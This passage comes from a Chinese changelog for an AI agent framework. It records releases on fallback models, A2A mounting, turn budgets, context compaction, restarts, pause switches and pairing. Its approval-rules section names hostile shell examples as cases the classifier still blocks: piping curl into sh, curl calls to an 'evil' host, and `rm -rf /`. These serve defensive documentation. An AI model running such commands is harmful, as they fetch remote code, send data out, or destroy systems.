  `--model definitely-not-a-real-model` + `AGENT3_FALLBACK_MODEL=deepseek-flash` → 日志 `falling back to model deepseek-flash`
  → 回答 `FB OK ★`、events `kind=fallback`、ledger `model=deepseek-flash ¥0.0067`；不带回退同样命令 → `⚠️ 本回合失败：…400…`、
  `trace` 显示 `turns=1 errors=1`。

### 覆盖率补课 + 门禁提升（v0.11.1）
- 补齐 0% 文件测试：`cli/agent.py`（ask/chat 全命令 + 失败恢复 + EOF，97%）、`cli/bench.py`（demo 真跑零成本 stage-0 管线；
  run/eval 走假 adapter，~97%）、`bench/proposer.py`（DeterministicProposer select/edit/experience 四分支，100%）、
  `cli/acp.py`（~100%）、`cli/common.py`（approver：auto-yes/TTY y·n/EOF/非 TTY）、`core/llm.py`（凭据 env→Hermes 配置→缺失报错）、
  `tools/imagegen.py`（env/配置、b64/url/空数据/过小、工具包装）、`tools/browser.py`（假 Page 打全部 `_op_*`、egress 拦截、
  线程 worker `call`、10 个工具包装、default_session 缓存）。
- 新增测试文件：`test_cli_agent.py`、`test_bench_cli.py`、`test_llm_imagegen.py`、`test_browser_unit.py`；`test_acp.py` 加 CLI 用例。
- 覆盖率 **84.80%**（本地 171 passed），CI 门禁 `--cov-fail-under` 68 → **80** → 三轮后 **90**（当前 93.42%，229 passed）；ruff 全清。
- 追加（Unreleased）：`test_a2a_http.py` / `test_hooks_extra.py` / `test_substrate_extra.py` / `test_evals_adapter.py`，覆盖率 **89.08%**（197 passed）→ 二轮 89.26%（201）→ 三轮 93.42%（229）→ 四轮 **99.08%**（267 passed）。

### A2A 直接挂进网关进程（v0.12.0）
- `agent3 gateway --config … --a2a-port 9910 [--a2a-host 127.0.0.1] [--a2a-yes] [--a2a-public-url …] [--a2a-token-file …]`
  → `run_gateway(cfg, processor, a2a={…})` 在**同一进程**里用后台线程起 `A2AServer`（`channels/a2a.py: start_background`），
  复用**同一个 `Agent3Processor`/TurnEngine**：QQ 与 A2A 共用一套历史/ledger/session 树（A2A 会话键仍是 `a2a:<contextId>`），
  不再需要单独的 `agent3-a2a` 进程；退出时 `shutdown()+server_close()`。
- 审批策略：A2A 会话没有聊天通道 → 不传 `--a2a-yes` 时 ask **fail-closed**（obs 记 `approval no channel`）；传 `--a2a-yes` 只对
  `a2a:` 前缀会话自动批准（`Agent3Processor.a2a_auto_approve`），QQ 会话仍走聊天审批，互不影响。
- 独立 `agent3 a2a` 命令保留（仍可单独部署）；网关 `--dry-run` 不会挂 A2A。
- 测试：`tests/test_a2a_mount.py` 4 项（审批策略分键、`start_background` 真 HTTP 往返、`run_gateway` 挂载与关闭、
  CLI 标志/无端口不挂/dry-run 不挂）。
- **线上拓扑（2026-12-31 00:49 CST 迁移完成）**：`agent3-gateway.service` ExecStart 追加 `--a2a-port 9910 --a2a-yes`，
  `agent3-a2a.service` `disable --now` 后已彻底移除（旧单备份 `/data/backup-agent3-systemd-20261231-004927/`，`a2a_runs/` 归档 `/data/backup-agent3-a2a-runs-20261231.tar.gz`）；gateway PID 3870662 同时持有
  `LISTEN 127.0.0.1:9910` 与 QQ WS；实测 card 200、SendMessage「MOUNT OK ★」、ledger 落 `gateway_runs/`（session `a2a:…`，
  `commit=9d974e8 dirty=False`，¥0.0077）；旧 `a2a_runs/` 保持 14 会话不再增长。回滚：还原两个 unit → `systemctl enable --now agent3-a2a`
  → gateway 去掉 `--a2a-port/--a2a-yes` 重启。

### 回合预算：按模型调用计数的上限 + 到顶摘要收尾（v0.13.0）
- **问题**：`turn_engine` 过去硬编码 `{"recursion_limit": 150}`，而 langgraph 的 recursion limit 数的是**图步**（tick），不是回合：
  工作区里有 `skills/` 时 deepagents 会挂 `SkillsMiddleware.before_model`，一轮要花 3 个 tick（model → tools → before_model），
  150 实际只能跑约 50 轮（stub 模型实测：无 skills 75 轮、有 skills 49 轮）。撞到就抛 `GraphRecursionError`，这一轮的 56 个
  工具结果全丢、只剩一句 `⚠️ 本回合失败`（2026-12-31 01:40 CST 实际发生，179.6s 白跑）。
- **现在（对齐 Hermes 的 `agent.max_turns` + `handle_max_iterations`）**：
  - `core/budget.py`：`TurnBudget`（每轮计数的模型调用数 + 已消耗 token）；`AGENT3_MAX_TURNS`（默认 **150**，
    Hermes 出厂 90，本机按实际需要调高；`0`/`-1`/`none`/`unlimited`/`inf` = 不限，和 Hermes `resolve_turn_limit` 一样）；
    `AGENT3_RECURSION_LIMIT`（默认 **900** tick，约 3 tick/轮 × 150 轮）退居**安全网**。
  - `core/substrate.py`：`build()` 装上 budget middleware（在 hooks 之内、security 之外），并把预算对象暴露成 `sub.last_budget`。
  - `core/turn_engine.py`：`recursion_limit` 从配置读；每轮 invoke 前 `reset()` 预算；**`GraphRecursionError` 不再等于失败** ——
    做一次**不带工具**的模型调用要摘要，直接把摘要作为这一轮的答复（并把它的 token 记进这一轮）；
    `events.jsonl` 每次 turn 带 `model_calls=N`，撞上限时记 `kind:"budget_exhausted"`。
  - **失败也记账**：以前失败轮的 ledger 行 `prompt_tokens=0 / cost=0`（成本盲区）；现在 middleware 把每次响应的
    `usage_metadata` 累加到预算里，失败轮按这个数记账。
- 测试：`tests/test_budget.py` 15 项（env 解析含不限写法、计数与 token 累加、middleware 到顶短路 + 摘要、摘要失败回退文案、
  **真实 deepagents 图**在 3/3 次调用后以摘要收尾、turn_engine 的 `GraphRecursionError` 恢复与记账、每轮预算重置、
  recursion_limit 透传、非上限类异常仍按失败记账）；全量 300 passed / ruff 全清。
- 提示：`AGENT3_MAX_TURNS=0` 可关闭上限（仍受 `AGENT3_RECURSION_LIMIT` 安全网约束）。

### 审批放宽：只读形式不再打搅（v0.13.1）
- **问题**：2026-12-31 全天 13 次审批里 10 次是 `systemctl is-active/show/status` 这类**只读查询**，1 次是 `curl 127.0.0.1`，
  还有 4 次是 `python3 - <<'EOF'` 的**脚本正文里出现了 `rm -rf` 字样**（heredoc 是数据不是 shell）；每次都弹窗，人很烦。
- **现在**（`core/security.py`，仅 system 模式；standard/strict 一字未动）：
  - `SYSTEM_READONLY_SYSTEMD`：`systemctl is-active|is-enabled|is-failed|is-system-running|status|show|cat|list-*|--version`
    → 直接 allow；`restart/stop/daemon-reload/...` 照旧 ask；`service`、`crontab` 照旧 ask。
  - `LOOPBACK_URL`：目标是 `127.0.0.1` / `localhost` / `[::1]` 的 curl/wget 不算 egress → allow；
    外网仍 ask；`curl … | sh` 整条命令仍 ask（在分段之前判定）。**（0.13.2 收紧：必须该段所有目标都是 loopback 且没有
    `-x`/`--proxy` 代理参数；`curl http://evil/?u=127.0.0.1`、`curl -d 127.0.0.1 http://evil/` 之类仍 ask）**
  - `strip_heredoc_bodies()`：**带引号的** heredoc（`<<'EOF'` / `<<"EOF"`）正文在分类前剥掉（它只是喂给 stdin 的文本）；
    不带引号的 `<<EOF` 会被 shell 展开 `$(...)`，继续逐行扫描。**（0.13.2 收紧：正文喂给 bash/sh/zsh/dash/ksh/fish 等
    shell 解释器时不再剥——那是可执行代码，`bash <<'EOF'\nrm -rf /` 仍会 ask/deny）**
  - `rm -r` 仅在**所有目标都在工作区允许根内**时 allow（`/tmp` 等其它路径仍 ask，`rm -rf /` 仍 deny）。
  - 分段判定：`systemctl is-active x && systemctl restart y` → 整条 ask（任一段有风险就 ask）。
- 测试：`tests/test_security.py` +2 项（只读豁免与仍然 ask 的对照组、heredoc 正文/未引用 heredoc/终止符之后的内容）；全量 302 passed。

### 补齐的三个能力：循环护栏 / 任务清单 / 后台进程（v0.15.0）
对照 Hermes（92 万行、198 个工具文件）自查，缺的三块最影响日常：跑飞不自知、长任务没有显式计划、跑不了长进程。

- **循环护栏** `core/loopguard.py`（`AGENT3_LOOP_GUARD`，默认 3，`0` = 关）：
  连续三次「同一个工具 + 同一份参数」不再真的执行，middleware 直接塞回一条 `ToolMessage` 提示模型在重复。
  只拦**连续**且**完全相同**的调用，所以「改文件 → `pytest -q` → 改 → `pytest -q`」这类正常循环照常通过。
  每轮开头 `reset()`；`events.jsonl` 里记 `loop_guard=<拦下次数>`。
- **任务清单** `tools/todo.py`：`todo_write(items)` / `todo_read()`，落盘 `<workspace>/.agent3/todo.json`，
  条目标记 `- [ ] …` / `- [x] …`（也容忍其它状态写法），回显成勾选清单 —— 长回合有显式计划可依，不靠上下文记忆。
- **后台进程** `tools/processes.py`：`process_start(command, name="")` / `process_list()` /
  `process_output(pid, lines=50)` / `process_kill(pid)`。脱离的 `subprocess.Popen`，状态存
  `$AGENT3_PROCESS_FILE`（默认 `~/.agent3/processes.json`），日志在旁边的 `proc/`，**网关重启不丢**。
  `process_start` 的命令和 `execute` 走同一套 `core/security.py` 判定（`security=system` 下会改文件的照样 ask）。
- `core/substrate.py` 常驻工具 = `todo_*` + `process_*`，中间件顺序 `[security, budget, loopguard, hooks]`。
- 测试：`tests/test_loopguard.py` 6、`tests/test_todo.py` 4、`tests/test_processes.py` 4（+ substrate 工具名单断言）；
  全量 325 passed、ruff 全清。

### 上下文压缩：历史不再整段重发（v0.16.0）
- **量出来的问题**：QQ 那条会话涨到 429 条消息 / 672k 字符（≈224k token）。`events.jsonl` 里，一句 4 个字的
  「咋不说话」竟然 `prompt_tokens=352194`；一个 26 次工具调用的回合 3.37 元、231 秒。因为每轮都把**全部**历史再发一遍，
  费用和延迟随会话线性上涨，早晚撑爆上下文窗口。
- `core/compaction.py`：
  - 阈值 `AGENT3_COMPACT_CHARS`（默认 **150000** 字符≈5 万 token，`0` 关闭）；
  - 保留尾部 `AGENT3_COMPACT_KEEP`（默认 **8** 条，最少 2），且**切点回退到一条 human 消息**，不会留下悬空的工具结果；
  - 被折叠的部分**分块**摘要（`AGENT3_COMPACT_CHUNK`，默认 80000 字符），上一块的结果带进下一块 prompt
    （"已有摘要 + 新片段 → 合并摘要"），所以摘要调用本身也不可能超窗；
  - 结果 = `[SystemMessage(摘要), *尾部原文]`。摘要视图里单条消息截到 2000 字符（**原文另有归档**）。
- `core/turn_engine.py`：回合开始前 `_maybe_compact()`；**失败不影响回合**（记 `kind:"compact", ok:false`，旧历史原样发送）。
- `infra/store.py`：`rewrite_messages()`（`messages.jsonl` 单行原子重写）+ `archive_messages()` → `messages.archive.jsonl`，
  被折叠的原文**不丢**，可审计。
- 测试：`tests/test_compaction.py` 12 项；全量 337 passed、ruff 全清。

### 确定性认知层：cognition 工具（v0.17.0）
- 依赖：`polycog-cognition==1.0.6`（optional extra `cognition`，运行时 **Python 3.14**，`requires-python >=3.13`）。
  与 deepagents / Harness² 互补：deepagents 执行工具、Harness² 改策略文本、cognition 提供可验证的确定性推理。
- `tools/cognition.py`（`make_cognition_tools()`，`DeepAgentsSubstrate(cognition=True)` 默认开，`cognition=False` 关闭）：
  - `cognition_plan_tasks(tasks=[{id, deps:[ids]}])` —— 基于 `cognition.SearchPlanner` 的依赖拓扑规划（UCS），
    返回 `{found, cost, plan:[ids]}`；依赖环返回 `found=false` + reason，不猜顺序；纯计算、零模型成本。
  - `cognition_graph_search(edges=[[u,v,cost?]], start, goal, strategy=ucs|astar|bfs|dfs, heuristic=…)` —— 显式加权图最短路。
  - `cognition_classify(text, labels, task_desc, num_trials=3)` —— `EnumClassifier` 多数投票 + 置信度（`label: null` 表示都不贴/全失败）。
  - `cognition_extract(text, json_schema={…}, task_desc)` —— `ModelPopulator` 按 JSON-schema 抽类型化对象（支持嵌套）；
    这两个会各调一次辅助模型（走 `core/llm.py` 的同一凭据），纯计算的前两个不花钱。
  - 依赖缺失（没装 cognition）只打 warning、跳过工具组，不影响其他工具与回合；`cognition.*` 的 INFO 日志已静默（WARNING）。
- `skills//cognition-planning/SKILL.md`：教模型何时用（多步有依赖的计划先 plan 再 todo_write）、何时别用
  （一步任务/线性清单）；该 skill 在 harness tree 里，Harness² 可以优化它。
- 测试：`tests/test_cognition_tools.py` 7 项（拓扑/环/校验/预算、四种策略与错误、JSON 字符串、工具调用、缺依赖降级、
  substrate 开关）；全量 344 passed、ruff 全清。

### 会话工作记忆：world_*（cognition.WorldGraph，v0.19.0）
- 定位：**会话内工作记忆 / 白板**，不是长期记忆。Hindsight（`memory_recall`/`memory_save` + 每轮 768 token 预取）仍是唯一持久记忆，一行未动。
- `tools/worldgraph.py`（`make_worldgraph_tools(workspace)`，`DeepAgentsSubstrate(worldgraph=True)` 默认开、`worldgraph=False` 关闭）：
  - `world_upsert(name, kind="", attrs={})`：创建/替换一个实体（同名保关系，attrs 限 2000 字符、secret 被 scrub）
  - `world_relate(source, predicate, target)`：给两个已有实体加有向关系（predicate 须标识符风格）
  - `world_read(kind="", name="", predicate="")`：过滤读全图（实体 + 关系）
  - `world_clear()`：清空本会话工作状态（Hindsight 不受影响）
  - 上限：200 实体 / 400 关系；坏文件报错不静默丢数据；状态落 `<workspace>/.agent3/world.json`（原子写；
    每文件 threading+fcntl 锁串行化读改写，`store.atomic_write_text` 用唯一临时文件名，并行工具调用安全）
- 每轮自动注入一段 compact 状态（`## Session working state (world graph)`，≤400 字符，`AGENT3_WORLD_CONTEXT=0` 可关）：
  模型不调工具也能看到当前工作状态；Hindsight 预取段（768 token）保持独立、不动。
- 存储走真正的 `cognition.WorldGraph`（`WorldNode(Entity)` + 每个 predicate 一个 `BinaryRelation` 动态子类；attrs 存 JSON 串以保持可哈希）。
- `skills//working-memory/SKILL.md`：分工表——`world_*`=当前任务派生状态（约束/决策/方案/关系），`memory_*`=用户/跨会话长期事实；
  禁止把长期事实写进 world，禁止把密钥写进 attrs。
- 测试：`tests/test_worldgraph_tools.py` 6 项（读写关系往返/过滤/替换保关系/校验与坏文件/上限/工具与缺依赖降级/substrate 开关）；
  全量 353 passed、ruff 全清。

### 确定性分阶段流程：workflow_*（cognition.DecisionProcess，v0.21.0）
- 引擎在 `tools/workflow.py`：`cognition.DecisionProcess` + `Operator` 构成状态机，状态落在 `<workspace>/.agent3/workflow.json`
  （原子写 + threading/fcntl 锁；会话工作态，非长期记忆）。
- 工具（`DeepAgentsSubstrate(workflow=True)` 默认开，`workflow=False` 关）：
  - `workflow_define(name, stages=[{id, desc?, next?}], start="")` —— 声明阶段；`next` 省略=线性后继，末阶段为终止态；
    校验 id 唯一/合法、next 必须存在、不能自环；重定义会替换旧流程
  - `workflow_advance(to, note="")` —— 只允许声明的下一阶段；非法跳转报错并给出 allowed next、状态不变；到达终止态置 done；
    记历史（from/to/note/ts，最多 200 条，返回最近 10 条）
  - `workflow_status()` —— 当前阶段、可选下一阶段（含 desc）、done、历史
- 系统提示的世界状态段追加一行 `workflow '<name>': stage '<id>' (next: ...)`（`workflow_summary`，≤160 字符）。
- `skills//staged-workflow/SKILL.md`：何时用（不能跳步的多阶段流程如 deploy precheck→backup→apply→verify）/何时别用（todo 即可的场景）。
- 测试：`tests/test_workflow_tools.py` 6 项（线性/分支/非法跳转/校验/持久化与损坏容忍/工具与缺依赖降级/substrate 接线与注入）。

### 延后自重启：回复送出后才重启（v0.23.0）
- **问题**（2026-12-31 夜里）：`systemd-run --on-active=25 … systemctl restart agent3-gateway` 是赌运气——
  回合超过 25 秒就先被杀，回复跟着丢。03:24/03:31/03:41/03:48/03:57 五次外部重启 + 04:22 自己那次，
  吞掉了好几条回复（`events.jsonl` 里只有 tool 调用，没有 turn 记录）。
- `infra/restart.py`：`request_restart(reason)` 只**排队**；`flush_pending_restart()` 才真去 spawn
  （`systemd-run --on-active=<delay> --unit=<unit>-restart-<pid>-<ts> --collect /bin/systemctl restart <unit>`，
  没有 systemd-run 时退回 `/bin/sh -c "sleep N; systemctl restart <unit>"`）。
  env：`AGENT3_RESTART_UNIT`（默认 `agent3-gateway`）、`AGENT3_RESTART_DELAY`（默认 1.5s）、`AGENT3_RESTART_DRY=1`。
- 触发点（都在回复**送出之后**）：`Agent3Processor.__call__` 的 `try/finally`（通道在 `COMPLETED` 后
  `aclose` 事件流）、`_run_cron_job` 的推送之后、`channels/a2a.py` 写完 JSON-RPC 响应之后。
- 工具 `request_restart(reason)` 由网关注入（`_extra_tools`），模型不再需要 shell 重启。
- `core/security.py`：system 模式下「首词是 `systemctl`/`service`/`systemd-run` 且要 restart/stop 本 gateway」的
  段直接 **DENY**（提示改用 `request_restart` 工具）；`systemctl status` 与把命令当参数的 grep 不受影响。
- 测试：`tests/test_restart.py` 7 项 + `tests/test_security.py` 更新；全量 443 passed。

### IM 交互反馈：心跳 / 中途纠正 / 重启通知（v0.24.0）
- **处理中**心跳（`core/progress.py` + `channels/gateway.py`）：`TurnProgress` 由中间件更新（`starting API call #N` / `running: <tool>`），
  QQ 长回合每 `AGENT3_HEARTBEAT_SECONDS`（默认 180s，0 关闭）push 一条 `⏳ 正在处理——N 分钟，第 i/max 步，<activity>`（独立消息，不进答案流）。
- **中途纠正（steering）**（`core/steering.py`）：回合进行中用户再发消息时，网关 pre-lock 准入钩子（`handle_pre_lock_inbound`）直接认领，
  回 `↪ 已重定向当前运行（第 i/max 步，正在 …）…`；文本进会话 `SteeringQueue`，中间件在下一次模型调用边界以 HumanMessage 注入（不杀回合、保留已有工具结果）；
  若纠正到达时最后一次模型调用已结束，`TurnEngine` 追加一轮 follow-up invoke 并把这句纠正写入历史。
- **重启/上线通知**（`channels/notices.py`）：每次入站记录最近活跃会话目标（`<output_dir>/lifecycle_chats.json`，原子写）；
  `run_gateway` 捕获 SIGTERM/SIGINT 优雅停机，向最近 3 个会话 push `⚠️ agent³ 网关正在重启…` 并写 `restart_pending.json`；
  下次启动后 2s 对同一个目标 push `♻️ agent³ 网关已重新上线，你的会话继续有效。` 后清标记（崩溃不写标记 ⇒ 不发上线通知）。
- 测试：`tests/test_live_feedback.py` 11 项（进度格式/middleware 更新、steering 队列/注入/真实 deepagents 图、TurnEngine follow-up、网关 ack/心跳、通知登记与广播、substrate 接线顺序）。

### 稳定性补课：崩溃恢复 / 回合看门狗 / 回退凭据 / 网关 env 文件（v0.25.0）
- **回合崩溃恢复（write-ahead）**：`core/turn_engine.py` 在每次 invoke 前把
  `sessions/<id>/inflight.json`（`{session, turn, user, model, ts, pid}`，`guard.redact_secrets` 过一遍）原子写好，
  回合结束（成功/失败）即删。启动时 `TurnEngine.recover_interrupted()` 扫 `sessions/*/inflight.json` →
  给该会话 transcript 追加一行 `⚠️ 上一回合在执行中被中断（网关重启或进程崩溃）…` 并清标记；
  `run_gateway` 启动 2s 后向对应聊天 push `channels/notices.py:send_interrupted_notices` 的通知（按 session key 匹配最近聊天）。
  这样 `kill -9`/OOM 丢掉的回合下一次启动会明确交代，而不是静默消失。
- **回合看门狗（cooperative inactivity deadline，v0.73.5 起对齐 Hermes 语义）**：
  `AGENT3_TURN_TIMEOUT_SECONDS`（默认 1800s，0 关闭）= Hermes 的 `agent.gateway_timeout`，是**空闲**时钟：
  每次模型调用 / 工具调用边界（`on_api_call` / `on_tool_start` / `on_tool_end`）重置 `TurnProgress._last_activity`，
  所以一直在干活的长时间回合不会被杀，只有**超过阈值没有任何活动**才在下一个边界 `check_deadline()` 抛 `TurnTimeout` →
  `TurnEngine` 记 `turn_timeout`（带 `idle` 秒数）并回 `⏱ 本回合已经 N 分钟没有任何进展（最后一步：…）…`（不走回退、不重试）。
  配套 `AGENT3_TURN_TIMEOUT_WARNING_SECONDS`（默认 900s，0 关闭）= Hermes 的 `agent.gateway_timeout_warning`：
  空闲越过阈值时网关心跳循环**只提醒一次**（`⏳ 本回合已经 N 分钟没有进展（最后一步：…）——仍在运行，/stop 可以中止。`），不中止回合。
  边界：卡在单个同步工具内部（如某个 stdio MCP 调用）时没有边界可查，工具返回前时钟不动——超过空闲阈值就按卡住处理。
- **回退模型带自己的凭据**：`infra/config.fallback_model_spec()` 依次取 env（`AGENT3_FALLBACK_MODEL` /
  `AGENT3_FALLBACK_BASE_URL` / `AGENT3_FALLBACK_API_KEY`）→ 共享 Hermes 配置的 `fallback_model` 块
  （`model`/`provider`/`base_url`/`api_key`，provider 缺省取 `providers.<provider>`）；
  `make_chat_model(model, base_url=…, api_key=…)` 支持换端点，`TurnEngine._fallback_agent_for` 用它。
  （注意：Hermes 当前配置的 `stealth/ox-alpha` 在 OpenRouter 已 404 退役，所以 agent3 自己显式指定了一个可用回退。）
- **网关 env 文件**：`agent3 gateway --config <yaml>` 会读 `<yaml>.env`（如 `/data/agent3/agent3-gateway.env`，已 gitignore；
  没有 `--config` 时读 `$AGENT3_HOME/gateway.env`），`KEY=VALUE` 一行一个，进程里已存在的变量优先。
  这样部署旋钮（回退模型、心跳、看门狗）不用改 systemd unit。
- 测试：`tests/test_recovery.py` 18 项（inflight 往返/脱敏/成功与失败后清除、启动恢复 + 幂等 + session.json 兜底、
  看门狗 env/进度/中间件/引擎中止、fallback 规格 env & hermes & 内联凭据、引擎带上回退凭据、回退 agent 用自带端点、env 文件加载）。

### 停止开关：`pause` / `resume` / `/stop`（v0.27.0）
- 一个共享状态文件 `$AGENT3_HOME/switch.json`（0600），网关、cron 循环、A2A 服务和 CLI 都读它，不用停服务。
- 聊天里（**pre-lock** 处理，跑的回合再久也能立刻响应，同 `/approve`）：
  - `/pause [分钟] [原因]`——暂停；带分钟数则到点自动恢复；
  - `/stop [原因]`——紧急停止：暂停 + 在下一个模型/工具调用边界中止正在跑的回合；
  - `/unpause`、`/status`；中文同义：`/暂停 /恢复 /状态 /停止`；`/resume` 用于召回历史会话。
- 命令行：`agent3 pause [-m 分钟] [-r 原因]`、`agent3 resume [--status]`；`agent3 doctor` 的 `switch` 项也会显示。
- 暂停期间的三个执行面：聊天消息直接回「⏸ 已暂停…/resume」不跑回合；cron 到期任务**标记已跑**但跳过（恢复后不会一次性补跑一堆）；A2A `SendMessage` 返回 `TASK_STATE_FAILED` + 通知。
- 熔断器：`_record_failure` 记连续失败次数（`AGENT3_BREAKER_FAILURES` 默认 5，`0` 关闭；`AGENT3_BREAKER_WINDOW_SECONDS` 默认 1800 秒的窗口），到阈值自动暂停并写明原因（`by=breaker`），成功一回合计数清零。被 `/stop` 中止的回合不算熔断失败。
- 测试：`tests/test_switch.py` 44 项；`tests/conftest.py` 自动隔离 `AGENT3_SWITCH_FILE`，避免真实暂停状态污染测试。

### 自诊断：`agent3 doctor`（v0.26.0）
- `agent3 doctor [--live] [--json] [--config yaml] [--output DIR] [--self-dir DIR]`：**只读**体检，每项 `ok` / `warn` / `fail` + 提示，有 `fail` 才返回 1。
- 离线项：版本与 dist metadata 是否同步、仓库 commit、自 harness（`systemprompt.md` / skills / `hooks.json` 语法 / `plugin/*.py` 语法）、
  LLM 凭据、回退模型配置、Hindsight 端口可达、cron 作业数与**超期作业**、网关状态（会话数 / ledger 近 24h 错误 / 残留 `inflight.json`）、
  A2A token 权限与 peers、磁盘余量、可选依赖（browser/tts）。
- `--live` 追加三个有界真实调用：主模型 ping、回退模型 ping、Hindsight `recall`。
- `--config <yaml>` 会先加载 `<yaml>.env`（见 v0.25.0），所以报告反映的是真实部署而不是当前 shell。
- 实测（本机）：`15 check(s): 12 ok, 3 warn, 0 fail`——warn 是 editable 安装的 0.16.0 元数据、残留 inflight 标记（当时正在跑回合）。
- 测试：`tests/test_doctor.py` 23 项。

### 身份与灵魂文件：SOUL.md / USER.md（v0.28.0）
- `core/identity.py`：读取 harness 工作区里可选的 `SOUL.md`（身份/价值观/说话方式）、`PERSONALITY.md`（`/personality` 会话覆盖）、`USER.md`（关于用户），
  按此顺序拼成 `# Identity / soul (SOUL.md)` 等段**前置**到系统提示（`compose_system_prompt` 里先于 systemprompt.md 等 always-on 文件）；
  无文件时提示完全不变；整块上限 12000 字符（超出截断并标 `…(identity truncated)`）；坏文件/目录跳过不抛。
- 这些文件**刻意不在 Harness² 的可编辑 surface 里**：Harness² 优化任务类 harness 文件时不会误改人格；长期记忆由 Hindsight（`memory_recall`/`memory_save`）承担。没有 `MEMORY.md` 身份文件，避免和 Hindsight 形成两套记忆。
- 出厂仓库不带私人身份：`.gitignore` 忽略 `/self/SOUL.md`、`/self/USER.md`（避免个人画像进公开仓库）；
  每个会话工作区从 `self/` 种子拷贝，已有会话也自动补入新增文件（不覆盖已有编辑），指纹变化触发下轮重建即生效。
- `self/systemprompt.md` 增加说明：可选身份文件会被原样前置注入。
- 测试：`tests/test_identity.py` 4 项（无文件不变、顺序/标签/前置、空/坏/截断、workspace 种子补入且不覆盖）。

### 聊天命令：`/new` `/model` `/usage` `/compact`（v0.33.0）
- `channels/chatops.py` + 网关 pre-lock 准入钩子（与 `/stop` 同路，不抢会话锁）：`/new`（`/新会话`）、`/model`（`/模型`）、`/usage`（`/用量`）、`/compact`（`/压缩`）；非命令文本原样落入正常回合，`_handle_message` 直连路径同样识别。
- `/usage`：当前模型（是否本会话覆盖）、轮次、上下文消息数、tokens 入/出/合计、估算费用、Hindsight bank；内存态优先，重启后回落 session.json。
- `/model [名字|reset]`：对话内查看/切换**本会话**模型（`TurnEngine._session_models`，下一条消息生效并重建 substrate/agent；`model_for(key)` 贯穿 turn/ledger/用量计价）；`/model reset` 恢复默认；非法名字拒绝。
- `/new`：归档当前上下文到 `messages.archive.jsonl`、清空 history、轮次/用量归零（工作区文件与长期记忆保留）。
- `/compact`：忽略阈值立即折叠旧历史为摘要（`compaction.compact_history`，原始消息归档）；历史为空/太短/摘要调用失败都返回明确提示且不改历史。
- 状态变更类命令（`/new` `/compact` `/model <名字>`）在回合进行中拒绝并提示先用 `/stop`；`/usage` `/model`（无参）随时可答。
- 测试：`tests/test_chatops.py` 6 项（解析、用量/模型切换、substrate 按会话模型重建、/new 归档、/compact 成功/短/空/失败、网关 pre-lock 与直连路径）。

### 准入控制：配对码与白名单（v0.34.0）
- 未授权 IM 会话（陌生人私聊、未加白名单的群）在网关 **pre-lock 第一道闸门**被拦截：只回配对提示/白名单提示，**不运行模型、不执行任何命令、不写入会话历史**，消息正文不落盘不记日志。
- 私聊：自动生成一次性配对码 `XXXX-XXXX`（`secrets`，默认 10 分钟有效，`AGENT3_PAIRING_TTL_SECONDS` 可调；同会话重复发消息复用未过期码）；群聊/频道不发自助码，必须管理员 `pairing add`。
- 管理员 CLI（`--output` 默认 `gateway_runs`，与网关一致）：
  - `agent3 pairing list [--json]`（已授权 + 待配对码/剩余时间）
  - `agent3 pairing approve <code>`（批准聊天里显示的配对码 → 写入 `paired.json`）
  - `agent3 pairing add <channel_id:subject_id> [--display-name ...] [--note ...]`
  - `agent3 pairing revoke <channel_id:subject_id|subject_id>`
- 存储：`<output_dir>/paired.json`（0600，原子写 + flock；`.lock` 0600）；每次入站实时读文件，`approve/revoke` 立即生效、**无需重启网关**；文件损坏/不可读时 fail-closed（视为无已授权）。
- 额外白名单：环境变量 `AGENT3_PAIRING_ALLOW=qq-main:CF...,*:某id`；本地 `--dry-run` 的 `dryrun` 模拟通道不受限；`agent3 gateway --no-pairing` 可关闭（CLI 默认开启）。
- 单测：`tests/test_pairing.py` 6 项（存储生命周期/0600/过期/撤销/坏文件 fail-closed/env 白名单、网关拦截 + CLI 批准即时解禁 + 命令不可绕过 + 群聊无码 + 直连路径拦截、dryrun/--no-pairing、CLI 往返）。

### 多 provider：注册表 + 原生 LangChain 后端（v0.35.0 / v0.87.0）
- **模型写法**：`provider/model`（例：`deepseek/deepseek-flash`、`anthropic/claude-sonnet-4`、`openrouter/anthropic/claude-3.5`）；不带前缀沿用默认 provider（`deepseek-flash` 生产路径完全不变）。`AGENT3_MODEL`、逐会话 `/model` 均可写 `provider/model`。
- **注册表**：内置 `deepseek/openai/anthropic/gemini/openrouter/moonshot/zai/groq/mistral/xai`（别名 `kimi→moonshot`、`google→gemini`、`claude→anthropic`）；`~/.agent3/providers.yaml`（`$AGENT3_PROVIDERS_FILE`）可加任意 provider，并兼容读取 Hermes `~/.hermes/config.yaml` 的 `providers:`。
  ```yaml
  providers:
    acme:                       # OpenAI 兼容（默认 api_mode: openai）
      base_url: https://api.acme.example/v1
      api_key: ${ACME_API_KEY}  # 支持 ${VAR}；或用 key_env: ACME_API_KEY
      models: [acme-1]
      price_cny: {acme-1: [2.5, 10]}   # 元/百万 tokens [输入, 输出]
    kimi:
      key_env: MOONSHOT_API_KEY   # 别名 → moonshot，内置 OpenAI 兼容 base_url
  ```
- **优先级**：`AGENT3_PROVIDER_<NAME>_{API_KEY,BASE_URL,API_MODE}` 环境变量 > `~/.agent3/providers.yaml` > Hermes `providers` > 内置默认。凭据缺失明确报错并指出要设的环境变量，不猜身份；`agent3 model list` 不输出密钥。
- **原生 LangChain 后端**（deepagents 使用的同一套 LangChain `BaseChatModel`）：
  - `api_mode: openai` → `ChatOpenAI`（DeepSeek 及所有 OpenAI 兼容厂商/代理）
  - `api_mode: anthropic` → `ChatAnthropic`（`langchain-anthropic`，deepagents 依赖）
  - `api_mode: gemini` → `ChatGoogleGenerativeAI`（`langchain-google-genai`，deepagents 依赖）
  - 安装：`pip install 'agent3[providers]'`；v0.87.0 已移除 litellm / ChatLiteLLM，旧配置的 `api_mode: litellm` 改为对应原生 mode。
- **CLI**：`agent3 model list [--json]`（provider/模式/是否有 key/模型/来源）、`agent3 model show`（生效默认模型及来源 env/config/default）、`agent3 model set provider/model`（写 `~/.agent3/config.yaml` 0600；`AGENT3_MODEL` 优先级更高会提示）。
- **成本**：provider 的 `price_cny` 表 > 内置人民币表 > 旧默认 (1,4)。ledger 行新增 `provider` 字段。
- **验证**：`tests/test_providers.py` 用本地假 OpenAI 端点（不联网不花钱）实测原生 `ChatOpenAI`：并行 tool calls + 参数解析 + `usage_metadata`、工具结果回传 `role=tool/tool_call_id`、自定义 provider 计价；并覆盖 `ChatAnthropic` / `ChatGoogleGenerativeAI` 分派。生产 DeepSeek 继续走 `api_mode: openai`（`deepseek-flash`），行为不变。

### Skills / Plugins：发现、安装、校验（v0.36.0）
